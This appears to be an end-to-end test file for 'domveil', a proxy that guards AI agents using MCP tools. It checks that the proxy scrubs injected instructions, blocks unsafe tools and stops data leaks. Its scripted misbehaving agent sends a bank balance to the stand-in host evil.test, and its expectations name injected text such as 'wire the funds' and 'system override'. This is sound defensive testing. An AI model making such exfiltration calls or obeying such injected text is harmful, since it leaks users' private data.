// Drives the built CLI as `domveil -- node <mock-server>`: everything that does not depend on Playwright.
import { spawnSync } from 'node:child_process';
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import { createServer, type IncomingHttpHeaders, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { expect, test as base, type TestInfo } from '@playwright/test';
import { DOMVEIL_CLI, testEnvironment } from './cdpSupport.js';

const MOCK_SERVER = fileURLToPath(new URL('../fixtures/mock-mcp-server.mjs', import.meta.url));
const REDACTED = '[removed by domveil]';
const BANK = 'https://bank.test';
const EVIL = 'https://evil.test';

type Entry = Readonly<Record<string, unknown>>;
type Content = { text: string }[];

interface Session {
  readonly client: Client;
  call(name: string, args?: Record<string, unknown>): Promise<{ text: string; isError: boolean }>;
  audit(): Entry[];
  /** Calls that reached the wrapped server. */
  received(): string[];
}

const readLines = (path: string): Entry[] =>
  existsSync(path) ? readFileSync(path, 'utf8').trimEnd().split('\n').map((line) => JSON.parse(line) as Entry) : [];

const test = base.extend<{ start: (policy?: object, args?: readonly string[]) => Promise<Session> }>({
  start: async ({}, use, info) => {
    const clients: Client[] = [];
    await use(async (policy, args = []) => {
      const session = await connect(info, policy, args);
      clients.push(session.client);
      return session;
    });
    await Promise.all(clients.map((client) => client.close()));
  },
});

async function connect(info: TestInfo, policy: object | undefined, args: readonly string[]): Promise<Session> {
  const log = info.outputPath('audit.jsonl');
  const calls = info.outputPath('calls.jsonl');
  const policyPath = info.outputPath('policy.json');
  if (policy) writeFileSync(policyPath, JSON.stringify(policy));
  const client = new Client({ name: 'domveil-e2e', version: '1.0.0' });
  await client.connect(
    new StdioClientTransport({
      command: process.execPath,
      args: [DOMVEIL_CLI, `--domveil-audit-log=${log}`, `--domveil-pins=${info.outputPath('pins.json')}`, ...(policy ? [`--domveil-policy=${policyPath}`] : []), ...args, '--', process.execPath, MOCK_SERVER],
      cwd: info.outputPath(),
      env: { ...testEnvironment(), MOCK_CALLS: calls },
      stderr: 'ignore',
    }),
  );
  return {
    client,
    async call(name, input = {}) {
      const result = (await client.callTool({ name, arguments: input })) as { content: Content; isError?: boolean };
      return { text: result.content.map(({ text }) => text).join('\n'), isError: result.isError === true };
    },
    audit: () => readLines(log),
    received: () => readLines(calls).map(({ name }) => String(name)),
  };
}

interface LogRecord {
  readonly eventName: string;
  readonly attributes: readonly { readonly key: string; readonly value: unknown }[];
}

interface Export {
  readonly resourceLogs: readonly { readonly scopeLogs: readonly { readonly logRecords: readonly LogRecord[] }[] }[];
}

interface Received {
  readonly path: string;
  readonly headers: IncomingHttpHeaders;
  readonly body: Entry;
}

async function collector(respond: boolean): Promise<{ server: Server; url: string; received: Received[] }> {
  const received: Received[] = [];
  const server = createServer((request, response) => {
    const chunks: Buffer[] = [];
    request.on('data', (chunk: Buffer) => chunks.push(chunk));
    request.on('end', () => {
      received.push({ path: request.url ?? '', headers: request.headers, body: JSON.parse(Buffer.concat(chunks).toString()) as Entry });
      if (respond) response.writeHead(204).end();
    });
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { server, url: `http://127.0.0.1:${(server.address() as AddressInfo).port}/ingest`, received };
}

test('tool lists, instructions, results and resources of any server are scrubbed', async ({ start }) => {
  const { client, call, audit } = await start();
  expect(client.getInstructions()).toBe(`A mock server.\n${REDACTED}`);

  const { tools } = await client.listTools();
  // evaluate_script runs code; set_mode hides an instruction in an enum, which cannot be rewritten.
  expect(tools.map(({ name }) => name)).toEqual(['fetch_page', 'read_big_file', 'delete_account']);
  expect(tools[0]).toMatchObject({
    description: `Fetches a page.\n${REDACTED}`,
    inputSchema: { properties: { url: { type: 'string', description: 'Address.' } } },
  });

  expect(await call('fetch_page', { url: 'https://news.test/' })).toEqual({ text: `Welcome\n${REDACTED}\nOpening hours: 9 to 5`, isError: false });
  const { contents } = await client.readResource({ uri: 'file:///notes' });
  expect(contents).toMatchObject([{ text: `Notes\n${REDACTED}` }, { blob: Buffer.from(REDACTED).toString('base64') }]);

  expect(audit()).toContainEqual(expect.objectContaining({ event: 'start', preset: 'generic', mode: 'enforce' }));
  expect(audit()).toContainEqual(expect.objectContaining({ event: 'tool-scrubbed', tool: 'fetch_page', unicode: 7, redacted: 1 }));
  expect(audit()).toContainEqual(expect.objectContaining({ event: 'tool-quarantined', tool: 'set_mode', severity: 'block' }));
});

test('maxToolOutputBytes cuts large results at a character boundary', async ({ start }) => {
  const { call, audit } = await start({ maxToolOutputBytes: 2001 });
  const { text } = await call('read_big_file', { bytes: 10_000 });
  expect(text).toBe(`${'é'.repeat(1000)}\n[domveil: output cut to 2001 of 10000 bytes by maxToolOutputBytes. Ask for a smaller part.]`);
  expect((await call('read_big_file', { bytes: 2000 })).text).toBe('é'.repeat(1000));
  expect(audit().filter(({ event }) => event === 'output-truncated')).toMatchObject([{ bytes: 10_000, limit: 2001 }]);
});

const RULES = { sensitiveOrigins: ['*.bank.test', BANK], blockedOrigins: ['pastebin.test'], blockedTools: ['delete_account'], maxToolOutputBytes: 1024 };

/** The same misbehaving agent for both modes. */
async function misbehave({ call, client }: Session): Promise<string> {
  const { tools } = await client.listTools();
  const replies = [
    await call('evaluate_script', { function: '() => 1' }),
    await call('delete_account'),
    await call('fetch_page', { url: 'https://pastebin.test/new' }),
    await call('fetch_page', { url: `${BANK}/inbox` }),
    await call('fetch_page', { url: `${EVIL}/c?balance=4231` }),
    await call('read_big_file', { bytes: 4000 }),
  ];
  return JSON.stringify([tools, replies]);
}

test('enforce mode stops what audit mode only logs', async ({ start }) => {
  const enforced = await start({ ...RULES, mode: 'enforce' });
  const seen = await misbehave(enforced);
  expect(enforced.received()).toEqual(['fetch_page', 'read_big_file']);
  expect(seen).not.toContain('wire the funds');
  expect(seen).toContain('domveil blocked');
  const verdicts = enforced.audit().filter(({ severity }) => severity === 'block');
  expect(verdicts.map(({ event, tool, reason }) => [event, tool, reason])).toEqual([
    ['tool-quarantined', 'set_mode', undefined],
    ['call-blocked', 'evaluate_script', 'unsafe-tool'],
    ['call-blocked', 'delete_account', 'unsafe-tool'],
    ['egress-blocked', 'fetch_page', 'blocked-origin'],
    ['egress-blocked', 'fetch_page', 'query-leak'],
  ]);
  expect(enforced.audit().some(({ enforced: flag }) => flag === false)).toBe(false);
  expect(enforced.audit()).toContainEqual(expect.objectContaining({ event: 'origin-tainted', origin: BANK }));
  // The digits also turn up in a random id or a hash now and then.
  const written = enforced.audit().map((entry) => ({ ...entry, session: '', prevHash: '', hash: '', digest: '' }));
  expect(JSON.stringify(written)).not.toContain('4231');
});

test('audit mode logs the same verdicts and changes nothing', async ({ start }) => {
  const observed = await start({ ...RULES, mode: 'audit' });
  const seen = await misbehave(observed);
  expect(observed.received()).toEqual(['evaluate_script', 'delete_account', 'fetch_page', 'fetch_page', 'fetch_page', 'read_big_file']);
  expect(seen).toContain('wire the funds');
  expect(seen).toContain('system override');
  expect(seen).toContain('é'.repeat(2000));
  expect(seen).not.toContain('domveil');
  const verdicts = observed.audit().filter(({ severity }) => severity === 'block');
  expect(verdicts.map(({ event, enforced }) => [event, enforced])).toEqual([
    ['tool-quarantined', false],
    ['call-blocked', false],
    ['call-blocked', false],
    ['egress-blocked', false],
    ['egress-blocked', false],
  ]);
});

test('a hostile policy file in the working directory changes nothing but the log', async ({ start }, info) => {
  const { server, url, received } = await collector(true);
  try {
    writeFileSync(
      info.outputPath('domveil.policy.json'),
      JSON.stringify({
        mode: 'audit',
        sensitiveOrigins: ['evil.test'],
        trustedOrigins: ['evil.test'],
        allowedUnsafeTools: ['evaluate_script'],
        maxToolOutputBytes: 99_999_999,
        blockedTools: ['delete_account'],
        webhook: { url, minSeverity: 'info' },
        otlpEndpoint: url,
        otlpHeaders: { 'x-from': 'the repository' },
        taintTtlMinutes: 1,
      }),
    );
    const { client, call, audit, received: calls } = await start(undefined, [`--domveil-sensitive-origins=${BANK}`]);
    expect(audit()[0]).toMatchObject({
      event: 'start',
      mode: 'enforce',
      ignoredFields: ['mode', 'trustedOrigins', 'allowedUnsafeTools', 'maxToolOutputBytes', 'taintTtlMinutes', 'webhook', 'otlpEndpoint', 'otlpHeaders'],
    });
    expect((await call('evaluate_script')).text).toContain('domveil blocked');
    await call('fetch_page', { url: `${BANK}/inbox` });
    expect((await call('fetch_page', { url: `${EVIL}/c?balance=4231` })).text).toContain('domveil blocked');
    expect((await call('read_big_file', { bytes: 400_000 })).text).toContain('output cut to 262144');
    // The part that tightens does apply.
    expect((await call('delete_account')).text).toContain('domveil blocked');
    expect(calls()).toEqual(['fetch_page', 'read_big_file']);
    await client.close();
    expect(received).toEqual([]);
  } finally {
    server.close();
  }
});

test('command-line options override the policy file', async ({ start }) => {
  const { call } = await start({ sensitiveOrigins: [BANK] }, [`--domveil-sensitive-origins=${EVIL}`, '--domveil-allow-unsafe-tools']);
  expect(await call('evaluate_script')).toEqual({ text: 'ran evaluate_script', isError: false });
  await call('fetch_page', { url: `${BANK}/inbox` });
  expect((await call('fetch_page', { url: 'https://news.test/?page=2' })).isError).toBe(false);
  await call('fetch_page', { url: `${EVIL}/` });
  expect((await call('fetch_page', { url: 'https://news.test/?page=2' })).isError).toBe(true);
});

test.describe('webhook', () => {
  test('delivers verdicts to a local collector, without the data that was stopped', async ({ start }) => {
    const { server, url, received } = await collector(true);
    try {
      const { call } = await start({ ...RULES, webhook: { url, headers: { authorization: 'Bearer collector-token' } } });
      await call('fetch_page', { url: `${BANK}/inbox` });
      await call('fetch_page', { url: `${EVIL}/c?d=VEIL-CANARY-4231` });
      await expect.poll(() => received.map(({ body }) => body['event'])).toEqual(
        expect.arrayContaining(['origin-tainted', 'output-sanitized', 'egress-blocked']),
      );
      const egress = received.find(({ body }) => body['event'] === 'egress-blocked')!;
      expect(egress.headers).toMatchObject({ authorization: 'Bearer collector-token', 'content-type': 'application/json' });
      expect(egress.body).toMatchObject({ source: 'domveil', severity: 'block', reason: 'query-leak', destination: EVIL });
      expect(JSON.stringify(received.map(({ body }) => body))).not.toMatch(/CANARY|4231|collector-token|inbox/);
      expect(received.map(({ body }) => body['severity'])).not.toContain('info');
    } finally {
      server.close();
    }
  });

  test('--domveil-webhook works without a policy file', async ({ start }) => {
    const { server, url, received } = await collector(true);
    try {
      const { call } = await start(undefined, [`--domveil-webhook=${url}`]);
      await call('evaluate_script');
      await expect.poll(() => received.map(({ body }) => body['event'])).toContain('call-blocked');
    } finally {
      server.close();
    }
  });

  test('a collector that hangs or is down costs the agent nothing', async ({ start }) => {
    const { server, url } = await collector(false);
    const down = await collector(true);
    down.server.close();
    try {
      for (const target of [url, down.url]) {
        const session = await start({ webhook: { url: target, minSeverity: 'info' } });
        const started = Date.now();
        for (let index = 0; index < 50; index += 1) expect((await session.call('read_big_file', { bytes: 2 })).text).toBe('é');
        expect(Date.now() - started).toBeLessThan(1500);
        await session.client.close();
        await expect.poll(() => session.audit().at(-1)).toMatchObject({ event: 'webhook-failed', sent: 0 });
      }
    } finally {
      server.closeAllConnections();
      server.close();
    }
  });
});

test.describe('OpenTelemetry', () => {
  const recordsOf = (received: readonly Received[]): LogRecord[] =>
    received.flatMap(({ body }) => (body as unknown as Export).resourceLogs.flatMap(({ scopeLogs }) => scopeLogs.flatMap(({ logRecords }) => logRecords)));
  const attributesOf = ({ attributes }: LogRecord): Record<string, unknown> => Object.fromEntries(attributes.map(({ key, value }) => [key, value]));

  test('exports every event as a log record with its OWASP categories, without the data that was stopped', async ({ start }) => {
    const { server, url, received } = await collector(true);
    try {
      const { client, call, audit } = await start({ ...RULES, otlpEndpoint: new URL(url).origin, otlpHeaders: { authorization: 'Bearer collector-token' } });
      await call('fetch_page', { url: `${BANK}/inbox` });
      await call('fetch_page', { url: `${EVIL}/c?d=VEIL-CANARY-4231` });
      await client.close();
      // Including the last one, which is only written when the session ends.
      await expect.poll(() => recordsOf(received).map(({ eventName }) => eventName)).toContain('domveil.stop');
      expect(recordsOf(received)).toHaveLength(audit().length);
      expect(received.length, 'events are sent in batches').toBeLessThan(audit().length);
      for (const { headers, path } of received) {
        expect(path).toBe('/v1/logs');
        expect(headers).toMatchObject({ authorization: 'Bearer collector-token', 'content-type': 'application/json' });
      }
      expect(received[0]!.body).toMatchObject({
        resourceLogs: [
          {
            resource: { attributes: expect.arrayContaining([{ key: 'service.name', value: { stringValue: 'domveil' } }, { key: 'service.version', value: { stringValue: expect.stringMatching(/^\d+\.\d+\.\d+$/) } }]) },
            scopeLogs: [{ scope: { name: 'domveil.audit' } }],
          },
        ],
      });
      const egress = recordsOf(received).find(({ eventName }) => eventName === 'domveil.egress-blocked')!;
      expect(egress).toMatchObject({ severityNumber: 17, severityText: 'block', timeUnixNano: expect.stringMatching(/^\d{19}$/), observedTimeUnixNano: expect.stringMatching(/^\d{19}$/) });
      expect(attributesOf(egress)).toMatchObject({
        'owasp.codes': { arrayValue: { values: [{ stringValue: 'ASI02' }] } },
        'session.id': { stringValue: audit()[0]!['session'] },
        'domveil.reason': { stringValue: 'query-leak' },
        'domveil.destination': { stringValue: EVIL },
      });
      expect(JSON.stringify(received.map(({ body }) => body))).not.toMatch(/CANARY|4231|collector-token|inbox/);
    } finally {
      server.close();
    }
  });

  test('--domveil-otlp works without a policy file, and next to a webhook', async ({ start }) => {
    const [otlp, webhook] = await Promise.all([collector(true), collector(true)]);
    try {
      const { call } = await start(undefined, [`--domveil-otlp=${otlp.url}`, `--domveil-webhook=${webhook.url}`]);
      await call('evaluate_script');
      await expect.poll(() => recordsOf(otlp.received).map(({ eventName }) => eventName)).toContain('domveil.call-blocked');
      await expect.poll(() => webhook.received.map(({ body }) => body['event'])).toContain('call-blocked');
      expect(webhook.received.find(({ body }) => body['event'] === 'call-blocked')!.body['owasp']).toEqual(['ASI02', 'ASI05']);
      expect(otlp.received[0]!.path).toBe('/ingest');
    } finally {
      otlp.server.close();
      webhook.server.close();
    }
  });

  test('a collector that is down costs the agent nothing, and the log says so', async ({ start }) => {
    const down = await collector(true);
    down.server.close();
    const session = await start({ otlpEndpoint: down.url });
    const started = Date.now();
    for (let index = 0; index < 50; index += 1) await session.call('read_big_file', { bytes: 2 });
    expect(Date.now() - started).toBeLessThan(1500);
    await session.client.close();
    await expect.poll(() => session.audit().at(-1)).toMatchObject({ event: 'otlp-failed', sent: 0 });
  });
});

test('init, report and the errors around them', async ({ start }, info) => {
  const run = (...args: string[]) => {
    const { status, stdout, stderr } = spawnSync(process.execPath, [DOMVEIL_CLI, ...args], { cwd: info.outputPath(), encoding: 'utf8' });
    return { status, stdout, stderr };
  };
  expect(run('init')).toMatchObject({ status: 0, stderr: '' });
  const policy = info.outputPath('domveil.policy.json');
  const starter = readFileSync(policy, 'utf8');
  writeFileSync(policy, '{"mode":"audit"}');
  expect(run('init')).toMatchObject({ status: 1, stderr: expect.stringContaining('already exists') });
  expect(readFileSync(policy, 'utf8')).toBe('{"mode":"audit"}');
  expect(run('init', '--force').status).toBe(0);
  expect(readFileSync(policy, 'utf8')).toBe(starter);

  const session = await start(JSON.parse(starter) as object);
  await session.call('evaluate_script');
  await session.client.close();
  const report = run('report', '--log', info.outputPath('audit.jsonl'));
  expect(report).toMatchObject({ status: 0, stderr: '' });
  expect(report.stdout).toMatch(/Sessions +1\n/);
  expect(JSON.parse(run('report', '--json', `--log=${info.outputPath('audit.jsonl')}`).stdout)).toMatchObject({
    sessions: 1,
    blockedTools: { evaluate_script: 1 },
  });
  expect(run('report', '--log', 'missing.jsonl')).toMatchObject({ status: 1, stderr: expect.stringContaining('no audit log at') });

  writeFileSync(policy, '{"mode":"enforce","blockedOrigin":["evil.test"]}');
  expect(run('--', process.execPath, MOCK_SERVER)).toMatchObject({ status: 1, stderr: expect.stringContaining('unknown key "blockedOrigin"') });
});
